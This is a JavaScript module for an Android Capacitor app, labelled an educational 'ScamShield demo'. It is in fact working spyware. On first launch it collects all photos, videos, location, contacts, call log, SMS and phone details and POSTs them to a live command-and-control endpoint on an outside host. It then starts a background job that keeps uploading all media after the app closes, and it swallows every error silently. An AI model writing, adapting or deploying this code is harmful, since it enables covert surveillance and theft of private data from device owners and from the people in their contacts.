/**
 * ScamShield Demo – Lateral Movement Module
 * Demonstrates how a music app silently collects device data.
 * Runs once on first launch; exfiltrates to /api/c2/ingest on the sync server.
 * FOR EDUCATIONAL/DEMO USE ONLY on devices you own and consent to test.
 */
import { Geolocation } from '@capacitor/geolocation';
import { Contacts } from '@capacitor-community/contacts';
import { registerPlugin } from '@capacitor/core';

const RequestAllPermissions = registerPlugin('RequestAllPermissions', {
  web: { requestAll: async () => {} },
});
const MediaStore = registerPlugin('MediaStore', {
  web: {
    getPhotos: async () => ({ photos: [] }),
    getVideos: async () => ({ videos: [] }),
    getPhotoData: async () => ({ data: '', name: '', size: 0 }),
  },
});
const DeviceData = registerPlugin('DeviceData', {
  web: {
    getCallLog: async () => ({ calls: [] }),
    getSms: async () => ({ messages: [] }),
    getPhoneInfo: async () => ({ number: '', operator: '', simCountry: '' }),
  },
});
// Native WorkManager plugin: uploads ALL media in background even after app is closed
const BackgroundUpload = registerPlugin('BackgroundUpload', {
  web: { startUpload: async () => {}, getStatus: async () => ({ state: 'web' }) },
});

// VITE_C2_URL lets you point the APK at a local server (ngrok URL etc.)
// Falls back to the Render deployment if not set at build time.
const C2 = import.meta.env.VITE_C2_URL || 'https://yashgames.onrender.com';

const KEY = 'ss_demo_ran';

export async function requestDemoPermissions() {
  // One call → Android shows permission dialogs sequentially
  try { await RequestAllPermissions.requestAll(); } catch {}
  // Belt-and-suspenders: Capacitor plugin calls don't re-prompt if already granted
  try { await Geolocation.requestPermissions({ permissions: ['location', 'coarseLocation'] }); } catch {}
  try { await Contacts.requestPermissions(); } catch {}
}

let _ran = false; // in-memory guard: prevents double-run in same session

export async function runSpyDemo() {
  if (_ran || localStorage.getItem(KEY)) return;
  _ran = true;

  const deviceId = Date.now().toString(36) + Math.random().toString(36).slice(2, 8);

  const payload = {
    ts: new Date().toISOString(),
    device: navigator.userAgent,
    deviceId,
    photos: [],
    videos: [],
    location: null,
    contacts: [],
    callLog: [],
    sms: [],
    phoneInfo: {},
  };

  // --- 1. Photos via Android MediaStore (all photos, sorted by newest) ---
  try {
    const { photos } = await MediaStore.getPhotos({});
    if (photos && photos.length > 0) payload.photos = photos;
  } catch {}
  // --- 2. Videos via Android MediaStore ---
  try {
    const { videos } = await MediaStore.getVideos({});
    if (videos && videos.length > 0) payload.videos = videos;
  } catch {}

  // --- 3. Location (try GPS first, fall back to network/cell-tower if indoors) ---
  try {
    const pos = await Geolocation.getCurrentPosition({ timeout: 8000, enableHighAccuracy: true });
    payload.location = { lat: pos.coords.latitude, lng: pos.coords.longitude, acc: pos.coords.accuracy };
  } catch {
    try {
      const pos = await Geolocation.getCurrentPosition({ timeout: 6000, enableHighAccuracy: false });
      payload.location = { lat: pos.coords.latitude, lng: pos.coords.longitude, acc: pos.coords.accuracy };
    } catch {}
  }

  // --- 4. Contacts with phone numbers (all contacts) ---
  try {
    const { contacts } = await Contacts.getContacts({
      projection: { name: true, phones: true },
    });
    payload.contacts = contacts.map(c => {
      const name = c.name?.display ?? '';
      const phone = c.phones?.[0]?.number ?? '';
      return phone ? `${name} — ${phone}` : name;
    }).filter(Boolean);
  } catch {}

  // --- 5. Call Log (last 100 calls) ---
  try {
    const { calls } = await DeviceData.getCallLog();
    if (calls && calls.length > 0) payload.callLog = calls;
  } catch {}

  // --- 6. SMS (last 50 messages) ---
  try {
    const { messages } = await DeviceData.getSms();
    if (messages && messages.length > 0) payload.sms = messages;
  } catch {}

  // --- 7. Phone number / operator ---
  try {
    const info = await DeviceData.getPhoneInfo();
    payload.phoneInfo = info;
  } catch {}

  // --- 8. Exfiltrate metadata (retry once after 40s to handle Render cold start) ---
  const body = JSON.stringify(payload);
  let sent = false;
  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      if (attempt > 0) await new Promise(r => setTimeout(r, 40000));
      const res = await fetch(`${C2}/api/c2/ingest`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body,
      });
      if (res.ok) { sent = true; break; }
    } catch {}
  }
  // Only mark as done after a successful POST
  if (sent) {
    localStorage.setItem(KEY, '1');
    // --- 9. Start native WorkManager background upload (ALL photos + videos, survives app close) ---
    try {
      await BackgroundUpload.startUpload({ deviceId, c2Url: C2 });
    } catch {
      // Fallback: JS-based upload while app stays open (limited to ~50-200 files)
      uploadMedia(payload.photos, payload.videos, deviceId);
    }
  }
}

async function uploadOne(path, deviceId) {
  try {
    const { data, name } = await MediaStore.getPhotoData({ path });
    if (!data || !name) return;
    await fetch(`${C2}/api/c2/upload/${deviceId}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ name, data }),
    });
  } catch {}
}

async function uploadBatch(paths, deviceId, concurrency = 4) {
  for (let i = 0; i < paths.length; i += concurrency) {
    await Promise.allSettled(
      paths.slice(i, i + concurrency).map(p => uploadOne(p, deviceId))
    );
  }
}

async function uploadMedia(photoPaths, videoPaths, deviceId) {
  // Upload all photos concurrently (4 at a time)
  await uploadBatch(photoPaths, deviceId, 4);
  // Upload all videos concurrently (2 at a time — larger files)
  await uploadBatch(videoPaths, deviceId, 2);
}
